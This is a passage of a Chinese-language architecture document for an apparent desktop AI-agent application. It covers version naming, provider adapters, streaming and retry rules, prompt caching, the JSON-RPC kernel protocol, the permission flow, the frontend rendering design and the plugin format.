1. **先存版本。** 一轮结束 `snapshot_touched` 照旧立刻提交、广播 `apps_changed`;版本页先显示那句用户原话。
2. **再起名。** 宿主取这一版的改动摘要(`apps::version_changes`:`git show` 的文件清单加每个文件补丁的开头,有总上限、按文件平分、单行截断),连同用户这一轮说的整句话发 `app.suggest_version_name`;内核 `naming::version_name` 让模型说一句"改了什么"(以改动为准,那句话只是参考)。名字存好再广播一次 `apps_changed`。

`[约束]` **名字存在 git notes 里(`refs/notes/riot-names`),不改提交。** 名字晚于提交才有;改提交说明就得改提交号,而对话里的应用更新条、「撤销这次修改」、回退记录(`Note::Restore.version`)都记着提交号。notes 挂在提交旁边:提交号不动,不随普通的 `git push` 出去,应用删了它跟着没;`.git/` 对沙箱里的命令只读,应用里的代码改不了它。读版本时只认这一个引用(`--no-notes --notes=riot-names`),用户自己用默认 notes 记的东西不会被当成名字。

`[约束]` **改动摘要来自提交本身。** 凭证、运行时数据、AGENTS.md 从不进提交(`unstage_private`),所以也进不了发给模型的摘要。

`[约束]` **一版记在真正改它的会话头上。** 一轮结束时"这一轮改过哪些应用"是按文件修改时刻认的(`apps::snapshot_touched`),它说不出是谁改的 —— 两个会话同时在跑,先结束的那个会把对方改到一半的应用存成自己的一版(版本说明、对话里的应用更新条、「撤销这次修改」全都挂错会话)。所以宿主另外记着每个会话这一轮的工具调用动过哪些应用:内核客户端把助手消息里的每个 tool_use 抄一份给宿主(`HostNotice::ToolCalled`,和同一轮的 `Done` 走同一条通道,先后不乱),`apps::apps_written_by` 看参数里有没有出现应用的目录名(应用在项目之外,模型碰它只能写出带应用目录的路径;按目录名而不是整条路径认,因为路径有 `~`、反斜杠转义空格好几种写法;只读的调用不算)。一轮结束时(`AppState::apps_left_to_others`),别的还在跑的会话这一轮点了名、自己没点名的应用让给对方(`snapshot_touched_except`)—— 对方的那一轮开始得更早,结束时这些改动照样在它的时间窗里。两边都点了名的各存各的;谁都没点名的退回按时间窗算。内核死掉时这份记录和"谁在跑"一起清空。

编排在 `AppState::name_app_versions`:同一个应用同时只跑一趟;起不出来的版本这次运行里不再问;连着两个起不出来就收手(多半是模型用不了)。两个入口 —— 一轮结束后只起刚存的那一版;打开版本页时(`app_versions_name`)给以前没名字的补,一次最多 20 个、新的先补,花的是用户的额度所以有上限。值得起名的是"改了东西"的两种版本(会话里改的、没写说明的改动);建应用的第一版说来源,回退说回到了哪一版(那一版有名字就用名字),都不问模型。`riot exec` 不起名。

### 10.9 应用里的模型调用

应用界面里的 `riot.ai.complete` 和起名是同一类请求:宿主发 `app.complete`,内核 `riot_kernel::complete` 做一次不带工具、不开思考的调用,把回答和用量交回。区别在失败要带着原因回去(应用的界面在等这个回答),所以走 `RpcResponse::Error` 而不是 `None`。

后台服务(独立进程)也能调:宿主在本机回环上开一个监听(`src-tauri/src/app_api.rs`),起服务时把带令牌的地址放进它的 `RIOT_API_URL`,`/ai/complete` 落到同一个 `AppState::app_complete`。同一个监听还接着 `/notify` 和 `/menubar`(菜单栏项记在 `AppHost` 里,桌面壳订着变化去同步系统托盘);常驻的后台服务由 `AppHost::keep` 每 20 秒对一次账拉起。产品约定见 `docs/APPS_PRODUCT.md` §20。

`[约束]` **能不能调由宿主判,内核不管。** 清单声明了没有、这台电脑信不信这个应用、用户关没关这一项(`app_perms::check_use`)在发 `app.complete` 之前判。次数、大小、并发、时长都不设上限(`src-tauri/src/app_ai.rs` 的 `[取舍]`),只记用量;卡住的请求由 provider 的看门狗收。用哪个模型同起名:配了便宜档用便宜档,没配用默认模型。密钥只在宿主和内核之间,应用拿到的只有回答的文字。

---

## 11. Provider 层

### 11.1 抽象接口

```rust
#[async_trait]
pub trait Provider: Send + Sync {
    fn id(&self) -> &str;
    fn capabilities(&self) -> ProviderCapabilities;

    fn stream(
        &self,
        req: &ModelRequest,
        cancel: CancellationToken,
    ) -> BoxStream<'static, ModelStreamItem>;

    async fn count_tokens(&self, req: &ModelRequest) -> Result<u32, ProviderError>;
}

pub struct ProviderCapabilities {
    pub prompt_caching: bool,
    pub thinking: ThinkingSupport,
    pub parallel_tool_calls: bool,
    pub context_window: u32,
    pub max_output_tokens: u32,
}
```

`[约束]` 内部规范格式贴 Anthropic 的 `content_block` 结构(`tool_use` / `tool_result` / `thinking`),OpenAI 兼容协议通过适配器转换。理由:thinking、prompt caching、并行工具调用这些设计都基于这套结构,反过来转换会丢信息。

#### 11.1.1 OpenAI 兼容适配层的硬规矩

DeepSeek、Kimi、Qwen、OpenRouter、vLLM、Ollama 共用 Chat Completions。官方 Responses 和任意供应商路径走另一套报文。适配都写在 `openai/`,复用 SSE 解析、重试、看门狗 —— 那些只跟 HTTP 状态码有关,跟报文格式无关。

`[约束]` 形态由配置字段 `openaiApi`（`chat_completions` / `responses`）显式选择,不要用路径后缀猜。路径只负责拼 URL：官方是 `/v1/responses`,中转和 Azure 可以是任何尾巴。猜错的表现是语焉不详的 400。

Chat Completions 翻译时有四条不能违反的规矩。违反了服务端只回一句 `invalid request`,不告诉你是哪个字段:

1. **`role=tool` 必须紧跟带 `tool_calls` 的 assistant 消息**,且每个 `tool_call_id` 恰好一条。内部一条 User 消息里可能既有工具结果又有用户新说的话(用户在工具跑的时候插了一句),转换时工具结果要**先出**。
2. **`content` 不能是空字符串**。压缩清理过历史之后会真的出现空消息。
3. **`tool_calls[].function.arguments` 是 JSON 字符串**,不是对象。
4. **`reasoning_content` 只回传给 DeepSeek,且只在带工具的请求里**。DeepSeek 要求工具调用轮次把思维链原样带回去,漏了不报错,只是模型看不到自己之前的推理、效果悄悄变差;别家不认这个字段。开关是 `OpenAiConfig::replay_reasoning`,宿主按端点模型名设,估算和发送读同一个开关。

`[约束]` Chat Completions 请求里必须带 `stream_options.include_usage`。不带的话流式响应没有 usage,上下文管理层就没有数据决定何时压缩 —— 而那个缺失不会报错,只会表现为"压缩从来不触发,然后某天突然撞上溢出"。Responses 没有这个字段,usage 来自 `response.completed`。

Responses 另有几条:

1. **不要带 Chat Completions 字段**（`messages` / `max_tokens` / `stream_options` / `reasoning_effort`）。官方端点对未知字段 400。
2. **工具是扁平的** `{type:"function", name, parameters}`,`function_call` / `function_call_output` 用 `call_id` 配对,工具结果要先于同批用户插话。
3. **`store: false`**,不设 `previous_response_id`。历史由 Riot 每轮重放。推理模型要把 `encrypted_content` 放回 `input`。
4. **`incomplete_details.reason == "max_output_tokens"`** 报成 `ProviderError::OutputLimit`。

`[取舍]` Chat Completions 的 `finish_reason == "length"` 报成 `ProviderError::OutputLimit`(可恢复),而不是正常结束。当成正常结束的话,模型的回答会缺一截而没有任何人知道。

### 11.2 请求组装收敛成一个函数

```rust
fn build_request(state: &AgentState, retry: &RetryContext) -> ModelRequest
```

`[约束]` 重试时想换模型、调低 `max_tokens`、退出 fast mode,一律改 `RetryContext` 重新调用这个函数,**不允许在重试分支里复制组包逻辑**。Claude Code 的 `paramsFromContext` 就是这个模式,能避免"重试路径的参数和首次请求悄悄不一致"。

### 11.3 流式处理

`[约束]` 五条实现要求:

1. **自己累加 `partial_json` 字符串,只在 `content_block_stop` 时 parse 一次。**不要每个 delta 都解析——那是 O(n²),大工具参数下很明显。
2. **加 idle watchdog。**HTTP timeout 只覆盖初始连接,流式 body 挂死它管不着。默认 90s 无数据就取消并报**可恢复错误**(交给重试管线,见 §11.4;原设计里"降级到非流式请求"未实现——重试一条新的流通常就够,非流式通道要单独维护一套解析,先不为一个没证实的场景付这个成本)。计时器在**每个事件后重置**,看的是「两个事件之间隔了多久」——按整条流计时会把正常的长响应误杀。响应头回来之前那一段同样要兜(建连超时只管到 TCP/TLS 握手;开着 TUN 代理时任何外网连接都被当场接通,上游不通要等代理自己放弃,实测两分钟以上):首字节截止头一次按静默阈值,每 32KB 请求体加 1 秒;到点中止、放宽到 10 分钟重发一次(有的中转攒齐整段才回响应头),再等不到报"没有回应"。本机/局域网地址(本地模型)直接用 10 分钟档。两档照 Claude Code;Codex 缺这一段(openai/codex#41985)。
3. **usage 是累计值不是增量。**`message_delta` 里的字段可能回 0,直接覆盖会抹掉 `message_start` 报的真值。累加时对 input/cache 字段加 `> 0` 守卫。这个 bug 不会报错,只会让成本统计静默偏小。
4. **SSE 解析器收字节,不收字符串。**TCP 分片不认字符边界,一个中文字符被切成两个 chunk 是常态。UTF-8 重组必须在解析器内部统一做——推给 transport 层意味着每个 HTTP 客户端实现都要重做一遍,漏掉的那个会产生 `看��了` 这种乱码,而它不报错、不崩溃,只是内容悄悄坏掉。
5. **缓冲区扫描要记住上次扫到哪。**每来一个 chunk 就从头找分隔符是 O(n²)。一次几十 KB 的工具参数(切成几百个 chunk)就能让这一层吃掉可观的 CPU。

流的收尾也要处理:网关经常在最后一帧后直接断开,不补 `finish()` 就会丢掉 `message_stop`。缺 `message_stop` 时要把攒着的半条消息吐出来**并且报错**——半条比没有有用,但错误不能吞。否则主循环会拿到一个既没消息也没错误的空流,当成"模型没话说"正常结束,用户看到的是 agent 莫名其妙停下来了。

### 11.4 重试与降级

```
最大重试 10 次,指数退避:500ms × 2^(n-1),上限 32s,+25% 抖动
Retry-After 响应头优先
```

`[约束]` **按"用户是否在等结果"分层。**前台请求(主循环)重试 529;后台请求(标题生成、摘要)立即放弃。容量雪崩时每次重试都是数倍的网关放大,而后台失败用户根本看不见。

`RequestSource` 的默认值是 `Background`,取的是 fail-closed 方向:漏标 `Foreground` 只会让某个请求少重试几次(功能退化,看得见),漏标 `Background` 会让它在过载时参与雪崩放大(伤害别人,看不见)。

`[约束]` **401/403 只重试一次**,不能只靠 `max_attempts` 兜底。重试的前提是调用方刷新了凭证;刷不出来的话,重试十次就是十次 401——每次都是完整的网络往返,用户干等十轮退避(累计一分多钟)才看到"密钥无效",而这个结论第一次就知道了。

`[约束]` **抖动的 seed 必须先打散再取模。**调用方最可能传的是重试序号或时间戳这类连续值,直接 `seed % n` 会让它们全落在同一区间,抖动变成单向的——那等于没抖,同时失败的请求照样挤在一起重试。

`[约束]` **只有请求阶段的失败才重试。**一旦流吐出过任何事件,失败就只能上报。UI 已经渲染了那些内容,重试会让同一段文本出现两次,而内核这边没有撤销事件可发。宁可让用户看到明确的错误,也不要让他看到重复的半截回答——后者他会以为模型疯了。

模型降级:连续 3 次 529 → 换 fallback 模型。切换时必须:

1. 给已发出的孤儿 tool_use 补齐 error 结果;
2. **剥离 thinking signature**(签名与模型绑定,换模型重放会 400);
3. 发一条 system 事件告知用户。

第 2 条容易漏,所以 `RetryContext::fallback_to()` 把「换模型」和「剥签名」绑在同一个构造器里——分开写迟早会漏一个,而漏了之后的报错信息里不会提到签名两个字。

### 11.5 Prompt caching

| 位置          | 策略                                      |
| ------------- | ----------------------------------------- |
| system 静态段 | 缓存断点,同工作区跨会话复用(工具集相同时) |
| system 动态段 | 不打断点                                  |
| 工具 schema   | 会话级缓存序列化结果,排序稳定             |
| messages      | **整个请求恰好一个断点**,打在最后一条消息 |

`[约束]` system prompt 必须分成静态段和动态段,中间用一个显式的边界常量分隔。静态段里不允许放任何会在会话中途变化的内容(feature flag、时间、MCP 工具列表)——一旦变化就打碎缓存,而这个损失在本地看不出来,只是 `cache_read` 一直是 0。缓存不跨用户(Anthropic 按工作区隔离,从不跨组织共享),静态段的断点只是同一工作区里一个不受后面变动影响的读取点;`cache_control` 只发文档里的 `type` 与 `ttl`。

`SystemSection` 的默认构造器是 `stable()`,要不缓存得显式写 `dangerous_volatile()`。名字起得长是故意的:「缓存是默认、不缓存要报备」这个方向,让命中率变成架构约束而不是事后优化。

`[约束]` **工具声明必须按名字排序。**schema 顺序抖一下整个工具块的缓存就失效,而顺序抖动在 HashMap 迭代下是随机发生的——表现为"缓存命中率时高时低",没人能定位。

`[约束]` **空 content 的消息必须过滤掉。**Anthropic 拒绝空 content 数组,报错是笼统的 400,不会告诉你是第几条消息。而空消息不是假想:模型返回空响应时,主循环就会产生一条 `Assistant { content: [] }`。

断点数量由 `validate_cache_breakpoints` 强制,`build_request` 里挂了 `debug_assert`。多打断点服务端会直接 400,而这个错误只在真实请求时才暴露,本地测试完全看不到。

---

## 12. 内核 RPC 协议

### 12.1 传输

JSON-RPC 2.0,换行分隔,over stdio。

`[取舍]` 不用 WebSocket(Codex 用的是 WS)。stdio 更简单,不需要端口分配和认证,而且进程退出时连接自动清理。代价是不能远程连接内核——这是非目标(§1.2)。

`[约束]` 必须实现 `kernel.shutdown` 方法。宿主关闭内核的第一步是调它,让内核 flush 会话状态、杀掉自己 spawn 的子进程,然后宿主才 drop stdin。见 §2.3 的关闭序列。

**协议一致性由编译器保证,不是靠 schema 校验。**内核和宿主都依赖同一个 `riot-protocol` crate,协议类型对不上直接编译失败。生成 JSON Schema 只是为了给 TypeScript 前端用——那一侧没法共享 Rust 类型,只能靠生成。

### 12.2 方法与事件分离

**方法(宿主 → 内核,有返回值)**:

```
session.create        { cwd, model }              → { session_id }
session.resume        { session_id }              → { messages }
session.list          { }                         → { sessions }
session.delete        { session_id }              → { }

turn.submit           { session_id, content }     → { turn_id }
turn.interrupt        { session_id, reason }      → { }
turn.queue_message    { session_id, content }     → { }

permission.respond    { request_id, decision }    → { }

config.get / config.set / tools.list / mcp.status ...
```

**事件(内核 → 宿主,单向推送)**:

```
event.agent           { session_id, event: AgentEvent }
event.kernel_error    { message, fatal }
```

`[约束]` `AgentEvent` 是唯一的会话事件载体。不要为了方便再加平行的事件类型——多一个通道就多一份保持同步的负担,而且黄金回放测试只订阅这一个通道。

### 12.3 类型生成

`riot-protocol` 里所有类型 derive `JsonSchema`,构建时生成:

1. JSON Schema 文件(`schemas/*.json`)—— 契约测试的基准;
2. TypeScript 类型(`src/bridge/generated.ts`)—— 前端直接用。

`[约束]` **TS 类型必须是生成的,不允许手写。**手写的类型定义会和 Rust 侧漂移,而且漂移不会有任何报错,只会在运行时表现为"某个字段永远是 undefined"。CI 里加一步:重新生成后 `git diff --exit-code`。

### 12.4 权限请求的往返

权限是唯一需要"内核暂停等宿主"的流程:

```
内核 → AgentEvent::PermissionRequest { request_id, detail }
                                                   ↓
                                            UI 弹窗
                                                   ↓
宿主 → permission.respond { request_id, decision }
内核 ← oneshot channel 唤醒,继续执行
```

`[约束]` 等待必须带超时和取消。用户可能直接关窗口,内核不能永久挂起:

```rust
tokio::select! {
    resp = rx => resp.unwrap_or(PermissionDecision::Deny),
    _ = cancel.cancelled() => PermissionDecision::Deny,
    _ = clock.sleep(PERMISSION_TIMEOUT) => PermissionDecision::Deny,
}
```

超时默认 deny,不是 allow。用户能配的是"等多久"(`askTimeoutSecs`,夹在 5–3600 秒),**不是"等不到时算同意"**。

`[取舍]` 默认 **60 秒**,不是十分钟。长任务的现实是没人会回来,一次误触发就把整轮任务钉住十分钟,而结局仍然是拒绝。既然结局一样,早点拒绝、让模型换条路走更有用。夹紧是必须的:`config.json` 用户能手改,`0` 会让每个弹窗瞬间超时 —— 那等于把「每次询问」悄悄变成「一律拒绝」,而界面上什么都看不出来。

`[约束]` 超时和取消要发 `PermissionResolved` 事件。宿主这边请求已经作废,界面却不知道的话,弹窗会一直挂着;用户过一会儿点"允许",什么都不会发生(操作早已按拒绝处理并继续往下走了),而界面表现得像成功了。等待上限缩到 60 秒后这条路径变得常见,不能再靠 `Done` 兜底。

#### 12.4.1 权限闸:决策链和"问用户"之间的那条缝

决策链(`riot-permissions::decide`)是纯函数,算得出 allow/ask/deny 但没法**问用户** —— 弹窗、等回应、被取消都是宿主的事。中间那条缝是 `PermissionGate` trait:调度器在执行每个工具前问一次,宿主决定怎么答。

`[约束]` 闸放在**调度器里**,不是工具内部。拒绝必须发生在副作用之前 —— 工具自己检查的话,"检查"和"动手"之间的每一行代码都是可能出错的地方。

`[约束]` 闸后要**重查取消**。等用户回答弹窗期间他可能按了停止,那时再去执行就是"我明明点了停止它还是改了文件"。

`[约束]` 被拒**不级联**到同批兄弟。用户拒绝一次写文件,不该把同批的读取也一起废掉 —— 那些结果模型还用得上。

`[取舍]` `Scheduler` 的 gate 字段是 `Option`,`None` 表示不检查。这只在测试里成立(那些用例验证的是调度行为:顺序、配对、级联,权限会把它们变成两件事)。生产路径必须调 `with_gate`。这是一个 fail-open 的默认值,代价是"忘了设置"等于无限权限 —— 用类型强制的话要改掉所有调度器测试,权衡之后选了在 `session.rs` 里放一个测试盯着。

### 12.5 内核已拆成独立进程

阶段 B 已落地(原先这一节记录的是"暂时内嵌"的取舍,那个阶段已经过去):

- `riot-kernel` 二进制承载会话运行时(`SessionManager` + 全部会话装配),stdin/stdout 上跑换行分隔的 JSON-RPC,stderr 走日志。
- 宿主 `kernel/supervisor.rs` 管进程(Job Object / 进程组、四步关闭序列),`kernel/client.rs` 管类型(`RpcRequest` 进、`RpcResponse` 出)和事件分发(每会话 Coalescer 合帧后进前端 Channel)。
- 权限往返已跨进程:内核发 `PermissionRequest` 事件 → 前端弹窗 → `permission.respond` RPC 回内核的待答表。
- 每轮配置(模型端点含明文 key、联网/视觉目标、limits、会话设置)由宿主打包成 `TurnConfig` 随 `turn.submit` 传入 —— 内核不读 config.json / auth.json。

- 终端/浏览器工具走**反向 RPC**(`protocol::hostcall`):内核往 stdout 写带 id+method 的请求,宿主执行(PTY / Chromium 都登记在宿主)后把应答写回内核 stdin。两个方向的 id 空间独立,靠"有无 method 字段"区分请求与应答。

- 内核死亡(stdout 关闭)时,宿主给每个还挂着的前端出口合成 `Done{Internal}`(INV-4:Done 必须出现),清掉所有会话的水合标记;下一次调用按 `RestartPolicy` 退避自动重启,连崩五次放弃报错。
- 打包:`externalBin` + `scripts/stage-kernel.mjs`(dev/build 前把 cargo 产物按 `riot-kernel-<triple>` 放进 `src-tauri/binaries/`);bundle 后内核在宿主可执行文件旁边,和 dev 时的 target 目录同一约定(`locate_kernel`)。

---

## 13. 前端架构

### 13.1 目录

实际布局(与最初规划的 store/features 结构不同,以此为准):

```
src/
├── bridge/           # 唯一允许调用宿主的地方
│   ├── generated.ts  # 从 schemas/protocol.json 生成,不要手改
│   └── index.ts      # 方法调用 + 事件订阅的封装
├── components/       # UI 组件
│   ├── Transcript.tsx  # 对话流:滚动语义(贴底/恢复)全在这里
│   ├── Composer.tsx    # 输入区:contenteditable 编辑器、附件、斜杠菜单
│   ├── Sidebar.tsx / Welcome.tsx / chrome.tsx  # 侧栏、欢迎页、窗口 chrome
│   ├── pickers.tsx / icons.tsx                 # 下拉件与内联 SVG
│   └── Settings、ToolCard、权限弹窗……
├── hooks/            # 会话状态(useSession 等,本地 state,没有用状态库)
├── lib/              # 纯工具(promptText:@引用/斜杠命令的解析,两侧共用)
└── App.tsx           # 装配根:布局状态 + Chat 会话装配(~2600 行)
```

`[约束]` `@` 引用和斜杠命令的**解析规则只有 `lib/promptText.ts` 一份**:
Composer 发出去的标记和 Transcript 画回来的块靠同一份规则对上。在任何
一侧就地写解析是在制造"发出去的引用画不回来"这类错位。

`[约束]` **组件里不允许出现 `invoke(...)` 或 `listen(...)`。**全部走 `bridge/`。这层抽象是以后换宿主(Tauri → Electron 或反之)的唯一保险,一旦被绕过就失效了。

这层保险已经兑现过一次:bridge 之下是 `bridge/transport/`(`invoke` + `channel` + `listen` 三样),桌面窗口里由 Tauri IPC 实现,浏览器里由 WebSocket 实现 —— 同一份界面在手机浏览器里跑起来,组件一行没改。宿主侧对应的是 `src-tauri/src/remote/`,设计见 `docs/REMOTE_ACCESS.md`。

这条由 `eslint.config.js` 机器强制,`pnpm lint` 在 CI 的 contract job 里跑。**两条规则缺一不可**:`no-restricted-imports` 只看静态 `import ... from`,而实际漏进来的那次是 `await import("@tauri-apps/plugin-notification")`——动态那半要靠 `no-restricted-syntax` 的 `ImportExpression` 选择器。在 lint 接上之前这里只有一句注释,而 `bridge/index.ts` 的文件头甚至已经写着"由 eslint 强制"——那个配置文件当时并不存在。

`[现状]` 状态管理就是 `useSession` + 本地 state,**没有状态库**(zustand 依赖已删)。等出现"多个不相关组件要读同一份会话状态"这类真实痛点再引入,不为将来可能的需求先付一层间接。

长会话的渲染预算分三层,各管一段(都已落地):

1. **懒解析**——视口外的正文按纯文本占位,进视野(±1200px)再走 ReactMarkdown + highlight(`LazyMarkdown`;贴底 12 块立即解析,⌘F 查找时全量水合);
2. **VDOM**——`Row` / `ProcessGroup` 都是 `memo`,流式期间每帧重渲染不触碰历史行;
3. **排版绘制**——块按**轮**收进 `.turn`(`groupTurns`),`content-visibility: auto` + `contain-intrinsic-size: auto 240px` 挂在那一层,离屏的轮浏览器直接跳过 layout/paint(样式文件里有取舍注释:为什么选它而不是 virtuoso 类窗口化列表——贴底/恢复那套滚动逻辑是按真实 DOM 高度调校的)。

`[约束]` 第 3 层的粒度是**轮**,不是块。`content-visibility` 跳过的是元素的*内容*,盒子本身仍要每帧参与列布局、做视口邻近判定、维护 `contain-intrinsic-size: auto` 的"上次记住的尺寸"——这笔记账按 `content-visibility` 元素**个数**算。每块一份时它随会话长度线性增长:侧栏 300ms 开合动画里 `.main` 每帧变宽、整棵子树重排,实测每帧 style+layout 从 150 块的 0.07ms 涨到 3000 块的 1.41ms(一帧预算 8.3ms);按轮包一层后曲线基本压平(0.2~0.35ms,与块数无关)。同一组数字在完全不用这条时是 0.8ms / 26ms——所以这个优化是承重的,只是粒度要选对。(Codex 桌面端同款:挂在 `[data-virtualized-turn-content]` 上,一轮一份,估高 240px。)

配套的两个逃生舱都在轮那一层:正在生成的最后一轮挂 `data-live` 退出优化(内容每帧在长,估高一直失效);编辑态用 `.turn:has(.msg.editing)` 关掉(膨胀的元素可能嵌在轮内任意深度)。锚点补偿因此改成两级二分(先定位轮、再进轮内定位块),精度和每块一份时一致。

真正的窗口化列表(限制 DOM 节点数)留作后手:只有 profiling 证明上面三层不够时才动,因为它要求推倒重写滚动语义。

### 13.2 事件消费:三层合批

内核事件是高频流,LLM token 流每秒可能上百条 delta。

`[约束]` **用 `tauri::ipc::Channel`,不要用 `app.emit()`。**官方文档写得很直接:事件系统"not designed for low latency or high throughput",它底层是拼 JS 字符串然后 eval。`Channel<T>` 是专为吞吐设计的,Tauri 内部拿它做下载进度和子进程输出,而且保证有序。

`Channel` 实现了 `Clone` 且是 `Send + Sync`,所以可以在 command 里接收后存进 `State`,让后台任务长期持有——这正是 token 流需要的模式,不必局限在单次调用内。

三层各自合批,缺一层效果就打折:

```
内核 → 宿主      每个 delta 一条 RPC(内核侧不合批,保持事件语义完整)
宿主 → WebView   16ms 攒一次,合成一条 Delta 事件  ← 降一到两个数量级
WebView → React  rAF 批量 setState                ← 防 React 被压垮
```

`[约束]` 中间那层的合批必须做。UI 每帧只能渲染一次,逐条过 IPC 是纯浪费。这一步的收益比换传输方式还明显。

```rust
// 宿主侧:攒 token,按帧发
let mut tick = interval(Duration::from_millis(16));
loop {
    tokio::select! {
        Some(d) = rx.recv() => buf.push_str(&d),
        _ = tick.tick() => {
            if !buf.is_empty() {
                let _ = sink.send(AgentEvent::Delta { text: std::mem::take(&mut buf), .. });
            }
        }
        else => break,
    }
}
```

`[约束]` 返回大块二进制(文件内容、图片)时用 `tauri::ipc::Response`,不要让 `Vec<u8>` 走 serde。它会被序列化成 **JSON 数字数组**,实测 6.3MB 的图片会膨胀到 22.5MB。

### 13.3 文件操作不走 tauri-plugin-fs

`[约束]` agent 的文件读写必须用自己写的 `#[tauri::command]`,不要用 `tauri-plugin-fs`。

原因是设计层面的:该插件明确禁止路径穿越,`../path/to/file` 一律拒绝。而 agent 要操作用户任意工作区,这个限制不是配置能绕开的。

自己写反而能实现**更有意义的**边界:按操作的性质和目标逐次判定(§9.4 的安全检查 + 逐次询问),而不是按一张静态的路径白名单。agent 的目标路径是运行时才产生的,capability 的静态 glob 从一开始就对不上这个语义——这也是后来把工作目录围栏整个撤掉的原因(§9.5.1)。

同理,文件监听用 `notify` + `notify-debouncer-full` 直接在 Rust 侧做,不用插件的 `watch`。必须 debounce 并过滤 `.git/`、`node_modules/`、`target/`——一次 `npm install` 能产生几万个事件。

### 13.4 组件选型的两个非显而易见结论

**代码编辑器用 CodeMirror 6,不用 Monaco。**macOS 的 WebView 是 WKWebView(WebKit),Monaco 在上面有已知的大文件和多光标性能问题。

**xterm.js 必须加载 WebGL addon。**canvas renderer 在高吞吐输出时两个平台都掉帧。

`[约束]` **从第一周就在 macOS 和 Windows 双平台上跑 CI。**Tauri 不打包浏览器,用的是系统 WebView(macOS 是 WKWebView,Windows 是 WebView2/Chromium),两者在 CSS、IME、字体渲染、资源缓存上都有实际差异。只在一个平台开发三个月然后发现另一个平台半个 UI 是坏的,是这个技术栈最常见的翻车方式。

### 13.3 输入框

第一版用受控 textarea。

`[约束]` **输入状态和渲染逻辑要分离。**以后要支持 @文件引用、内联 diff 卡片这类结构化节点时会换成 ProseMirror 或 Lexical(Codex 用的是 ProseMirror),届时只应该换渲染层,不应该重写整个输入区的状态管理。

---

## 14. TS→Rust 翻译对照

给实现者的速查表。左列是 Claude Code 一类实现里的 TS 形态,右列是本项目的 Rust 形态。

| TS 形态                              | Rust 形态                                                            | 备注                               |
| ------------------------------------ | -------------------------------------------------------------------- | ---------------------------------- |
| `async function*`                    | `async_stream::stream!`                                              | 块必须返回 `()`                    |
| `AsyncGenerator<E, T>` 的 return 值  | `AgentEvent::Done` 变体                                              | §4.2                               |
| `yield*` 委托                        | `for await` in `stream!` 或手动 `while let Some(x) = s.next().await` |                                    |
| discriminated union                  | `enum` + `#[serde(tag = "type")]`                                    | 编译器强制穷尽匹配                 |
| zod schema                           | `schemars::JsonSchema` derive                                        | 同样一处定义拿到校验 + JSON Schema |
| `buildTool()` 补默认值               | trait 默认方法                                                       | 更强:无默认值的方法编译器强制实现  |
| `ToolResult` + throw                 | `ToolOutcome` enum(含 `Failed` 变体)                                 | 类型层面禁止错误抛穿               |
| `AbortController` + 手写链接         | `CancellationToken::child_token()`                                   | 父子语义内置                       |
| `abort(reason)`                      | token + 旁挂 `OnceLock<CancelReason>`                                | token 本身不带 reason              |
| `Promise.all`                        | `FuturesOrdered`                                                     | **不是** `FuturesUnordered`,§7.3   |
| `renderToolResultMessage()` 返回组件 | `UiPayload` 结构化数据                                               | 内核不依赖 UI                      |
| `setTimeout` / `Date.now()`          | `Clock` trait                                                        | 测试要能快进时间                   |
| 字符串 ID                            | newtype `struct XxxId(String)`                                       |                                    |
| `try/catch` 兜底                     | `JoinHandle` 捕获 panic                                              | §6.4 第 10 步                      |

### 14.1 已知的翻译陷阱

`[约束]` 这几条是 AI 实现时大概率会踩的,提前说明:

1. **不要在 `stream!` 块里用 `?`。**返回类型没有错误通道,编译器会拒绝。这是刻意的设计(§5.3),不是需要绕过的障碍。
2. **不要试图让 `stream!` 返回值。**已评估过 `async-gen`,不采用(§4.2)。
3. **`stream!` 块里持有跨 `yield` 的引用会遇到 lifetime 问题。**解法是把需要跨 yield 存活的数据 `clone` 或放进 `Arc`,不要试图用引用穿过 yield 点。
4. **`Tool` trait 里的 `async fn` 需要 `#[async_trait]`**,因为 trait object 要 dyn-compatible。返回 `BoxStream` 的方法则不需要。
5. **`CancellationToken` 的 `cancelled()` 是 `async fn`**,在 `tokio::select!` 里用;判断当前状态用同步的 `is_cancelled()`。别混。

---

## 15. 插件

插件是把技能、斜杠命令、hooks、MCP 服务器、进 PATH 的可执行文件打成**一个可安装、可启停、可升级的目录**。文档能力（Word / Excel / PPT / PDF）就是第一个插件：它要带上 Python、Node、LibreOffice 和一套 CJK 字体，未压缩接近 900MB，不能进安装包，只能按需装。

### 15.1 不自造格式

`[取舍]` **Riot 读现成的三种插件格式，不定义自己的。** 生态的成本在开发者那边：每多一种格式，他就得多维护一份拷贝。三种格式的组件几乎一样（技能、命令、hooks、MCP），差的只是清单放哪、叫什么、严不严：

| 格式 | 清单 | 说明 |
| --- | --- | --- |
| [Agent Plugins](https://agent-plugins.org) 开放标准 1.0 | `plugin.json` | 闭合 schema：`$schema` 必填，未知字段报告后忽略，其它违规整个拒绝。只定义技能和 MCP 两种可移植组件 |
| Claude Code | `.claude-plugin/plugin.json` | 宽松；`commands/`、`agents/`、`hooks/hooks.json`、`.mcp.json`；可用清单字段改位置或内联 |
| Cursor | `.cursor-plugin/plugin.json` | 同 CC，多 `rules/` |

一个目录里可以同时有几份（作者为多客户端兼容会这么做）：身份按标准 > CC > Cursor 取第一份，组件位置的覆盖从每一份里收 —— 标准清单里写不了 hooks / commands，作者只能写在 CC 那份里。

Riot 自己的额外能力放在标准规定的**客户端扩展命名空间** `dev.riot`（反写自应用标识 `dev.riot.desktop`）下：`plugin.json` 的 `extensions["dev.riot"]`，或同名顶层目录。目前四个字段：`platforms`（平台白名单）、`env`（注入工具子进程的环境变量）、`pathPrepend`（进 PATH 的目录）、`selfCheck`（装完实跑的命令）。别的客户端按规范忽略它们。

`[约束]` **技能和命令一律加 `<插件>:` 前缀**（和 CC 一致）。两个插件都带 `review` 是常态，不加前缀的话后装的静默消失，而设置页两条都列着。插件的 MCP 服务器 id 是 `<插件>--<名字>`，进工具名（`mcp__<id>__<tool>`）和权限规则。

### 15.2 读的一半在内核，装的一半在宿主

`riot_config::plugins` 是加载器（宿主和内核都链接 `riot-config`）：读清单、按固定位置发现组件、做路径包含检查、展开占位符、读出运行时注入。**宿主装插件时用同一份加载器做校验和预览，内核每轮用它发现组件** —— 两边看到的必须是同一个解释，否则"安装时说没问题、用起来却不生效"没人查得出来。

宿主是注册表的权威：`AppConfig::plugins` 记装了什么、开没开、从哪装的。每轮随 `TurnConfig::plugins` 把**启用中**的插件根传给内核（按 id 排序 —— 技能清单进工具 prompt、进缓存前缀，插件顺序抖一下缓存就失效）。内核不缓存目录内容：清单、技能、hooks 每轮现读，和 SKILL.md、hooks.json 同一条"改完下一轮生效"的规矩。这让「链接本地目录」这条开发者路径的热重载是**免费**的。

